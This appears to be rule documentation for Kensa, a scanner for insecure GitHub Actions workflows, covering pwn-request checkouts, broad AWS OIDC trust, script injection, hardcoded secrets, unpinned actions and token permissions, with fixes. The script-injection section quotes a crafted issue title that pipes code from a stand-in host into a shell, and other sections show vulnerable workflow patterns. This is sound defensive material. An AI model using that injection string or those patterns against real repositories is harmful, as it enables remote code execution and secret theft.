# Kensa rules

Each rule has an ID (used in `# kensa:ignore K5` comments), a usual severity,
and a test corpus in `testdata/<ID>/` with files that must and must not be
flagged.

| ID | Name | Usual severity |
|---|---|---|
| [K1](#k1) | dangerous-checkout | critical |
| [K2](#k2) | oidc-broad-trust | critical |
| [K3](#k3) | script-injection | high |
| [K4](#k4) | hardcoded-secret | high |
| [K5](#k5) | unpinned-action | high |
| [K6](#k6) | excessive-permissions | medium |

---

## K1

**dangerous-checkout: a privileged workflow checks out pull request code.**

`pull_request_target`, `workflow_run` and `issue_comment` workflows run in the
base repository with its secrets and a token that can write. That is safe
while they run only the base repository's code. Checking out a pull
request's head and then running anything from it (`npm install` runs
`package.json` scripts, `make` runs the Makefile) gives the fork's author
those secrets. This is the "pwn request" pattern.

```yaml
on: pull_request_target
jobs:
  build:
    steps:
      - uses: actions/checkout@<sha>
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # K1
      - run: npm ci && npm test                           # runs the fork's code
```

Kensa flags `actions/checkout` with a PR head `ref` or `repository`,
`refs/pull/...` refs, `gh pr checkout`, and `git fetch` of `pull/...` or of
the PR's head (`git fetch origin ${{ github.event.pull_request.head.sha }}`)
when the same script then checks out, merges or resets to it. A fetch that
only reads PR commits as data (`git show`, `git diff`) is not flagged.

A `workflow_run` workflow is dangerous only when a workflow that fires it runs
for pull requests (then `head_sha` is the fork's commit). Kensa looks up the
workflows named in `workflow_run: workflows:` in the same scan and checks their
triggers.

**Gates.** A job or step is skipped when its `if:` lets only trusted code
through, on every path: with `if: a || b`, both sides must be gated, and a
gate counts only as a whole `&&` part (`x && (gate || y)` is not gated). A
side that requires another event (`github.event_name == 'workflow_dispatch'
&& ...`) needs no gate. The gates are:

- `pull_request_target`: `github.event.pull_request.head.repo.full_name ==
  github.repository` (or `!github.event.pull_request.head.repo.fork`): a
  branch of this repository, whose author can already push; and
  `github.event.pull_request.merged == true`: code a maintainer has merged.
- `workflow_run`: `github.event.workflow_run.event == 'push'` (or
  `schedule`, `workflow_dispatch`, `release`), or
  `head_repository.full_name == github.repository`.

A gate on a job that this job `needs:` counts too: when that job is skipped,
so is this one (unless its `if:` uses `always()`, `failure()` or
`cancelled()`). The same holds for the label, actor or permission checks that
lower a finding to `high`.

**actions/checkout refuses fork code.** Since June 2026, `actions/checkout`
fails in a `pull_request_target` or `workflow_run` run that asks for the
fork's commit (`head.sha`, `merge_commit_sha`, `workflow_run.head_sha`), a
`refs/pull/...` ref or the fork's repository, unless the step sets
`allow-unsafe-pr-checkout: true`. That is v7.0.0 and later, and the backports
v6.1.0, v5.1.0, v4.4.0, v3.7.0 and v2.8.0, which the major tags `@v2` to `@v7`
now point to. Kensa does not report such a checkout. It still reports one
that opts in, an older exact release (`@v4.1.7`), a SHA pin without a version
comment (it cannot tell the version), and a checkout by branch name
(`github.head_ref`), which checkout does not stop.

| Severity | When |
|---|---|
| critical | a later step runs a command or a local action (`uses: ./...`) |
| high | as above, but the job needs an `environment` (which can require approval) or is gated on a label, actor or permission check (a fork author can push new code after the check passes) |
| medium | only published actions run afterwards; a build action can still execute the fork's files (a Dockerfile, a build script) |
| info | the ref is an expression Kensa cannot resolve (a step output), or the workflow that fires a `workflow_run` is not in the scan |
| none | nothing runs after the checkout |

**Fix:** build and test pull requests with the `pull_request` trigger, which
gives fork code a read-only token and no secrets. If a privileged step is
needed (commenting results), put it in a `workflow_run` workflow that reads
artifacts as data and never runs them.

## K2

**oidc-broad-trust: an AWS role trusts GitHub OIDC tokens from too many repositories.**

With OIDC, a workflow trades a token signed by GitHub for AWS credentials. Every
GitHub user can get a validly signed token for their own repositories, so the
role's trust policy must check the token's `sub` claim, which names the
repository and the branch or environment: `repo:OWNER/REPO:ref:refs/heads/main`.

Kensa reads JSON and YAML files (raw IAM policies, CloudFormation templates,
CDK `cdk.out` output) that contain a statement allowing
`sts:AssumeRoleWithWebIdentity` for `token.actions.githubusercontent.com`.

| Severity | Condition on `sub` |
|---|---|
| critical | none at all, or a wildcard in the owner (`*`, `repo:*`, `repo:my-org*/...`) |
| medium | any repository of the owner (`repo:my-org/*`) |
| low | any branch, tag, environment or PR of one repository (`repo:my-org/app:*`) |

**Fix:**

```json
"Condition": {
  "StringEquals": {
    "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
    "token.actions.githubusercontent.com:sub": "repo:my-org/app:environment:production"
  }
}
```

Requiring a GitHub environment lets you add reviewers and branch rules to it.
Not covered yet: Terraform (`.tf`), Azure and Google Cloud federation.

## K3

**script-injection: untrusted input is pasted into a script with `${{ }}`.**

GitHub replaces `${{ ... }}` with its value *before* the shell runs. An issue
titled `"; curl https://evil.example/x | sh; echo "` becomes part of the
script. Kensa checks `run:` scripts and `actions/github-script` `script:`
inputs for values that outsiders control: issue, PR, comment, review and
discussion titles and bodies, branch names (`github.head_ref`), commit messages
and author names, wiki page names. It also catches whole objects such as
`toJSON(github.event.comment)`.

It only reports a value the workflow's triggers can carry: an issue title in
a workflow that runs only on `push` is always empty. A value used twice on
one line is reported once.

Passing the value through `env:` is safe for the script itself, but not when
the script writes it to `GITHUB_ENV` (`echo "BODY=$BODY" >> "$GITHUB_ENV"`).
That file takes one `NAME=value` per line, so a body or commit message with a
line break can set any variable for the later steps (`BASH_ENV`,
`NODE_OPTIONS`), which then run the outsider's code. Kensa reports this for
values that can hold line breaks (bodies and commit messages) read through
the step's own `env:`, unless the script uses a random heredoc delimiter
(`NAME<<$DELIMITER`).

| Severity | Trigger |
|---|---|
| high | runs with secrets and a write token: `issues`, `issue_comment`, `pull_request_target`, `workflow_run`, `discussion*`, `gollum`, or a reusable workflow (`workflow_call`) whose caller is unknown |
| medium | `pull_request` (fork PRs get a read-only token and no secrets) or `push` |

**Fix:** pass the value through an environment variable. The shell reads it
as data:

```yaml
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "$TITLE"
```

## K4

**hardcoded-secret: a credential is written in the workflow file.**

| Severity | What |
|---|---|
| high | a known credential format: AWS access key IDs, GitHub tokens, Slack tokens and webhooks, Stripe live keys, Google API keys, npm tokens, private keys |
| medium | a literal value under a secret-like name in `env:` or `with:` (`API_KEY`, `password`, `token`), when it is one word of 12+ characters mixing letters and digits, with no placeholder words |

The `env:` of `services:` and `container:`, and names marking test values
(`E2E_ADMIN_PASSWORD`, `TEST_TOKEN`, `CI_...`, `MOCK_...`), are skipped: those
are credentials for throwaway databases and test servers that live only during
the job. A container's `credentials:` (a registry login) is checked. Under
`on:`, only the defaults of trigger inputs are checked, for known formats.
Reports show only the first four characters.

**Fix:** revoke the credential (it stays in git history), store the new one
as an encrypted secret, and read it with `${{ secrets.NAME }}`.

## K5

**unpinned-action: an action is used by tag or branch instead of a commit SHA.**

A tag like `@v4` can be moved to new code by whoever controls the action's
repository. In March 2025 the tags of `tj-actions/changed-files` were moved to
a commit that printed CI secrets into public logs, and every workflow using
a tag ran it. A full 40-character commit SHA cannot be moved.

| Severity | What |
|---|---|
| high | a third-party action or reusable workflow by tag or branch, or with no version |
| medium | GitHub's own action (`actions/*`, `github/*`) by branch; a `docker://` image by tag |
| low | GitHub's own action by tag |

**Fix:** `uses: owner/action@<full SHA> # v4.2.2`. Dependabot and Renovate
update SHA pins and keep the comment in step.

## K6

**excessive-permissions: the GITHUB_TOKEN has more permissions than needed.**

Every job gets a `GITHUB_TOKEN`. Without a `permissions:` block it gets the
repository's default, which is write access to everything for repositories
created before February 2023 and in many organizations. When a step is
compromised (K3, K5), the token's permissions are what the attacker gets.

| Severity | What |
|---|---|
| medium | `permissions: write-all` on the workflow or a job |
| low | no `permissions:` at the top and some jobs without their own (reported once per file; it depends on a repository setting Kensa cannot see). Not reported for reusable workflows (`on: workflow_call` only), which get their caller's permissions. A job that calls a reusable workflow of the same repository counts when that workflow sets no permissions either, since a called workflow can only lower the token it is given |

**Fix:**

```yaml
permissions:
  contents: read   # at the top; widen per job only where needed
```

---

## Ignoring a finding

Put `kensa:ignore` with the rule IDs on the flagged line or the line above it.
Without IDs, it ignores every rule on that line.

```yaml
- uses: actions/setup-node@v4 # kensa:ignore K5 (GitHub's own action, updated by Dependabot)
```
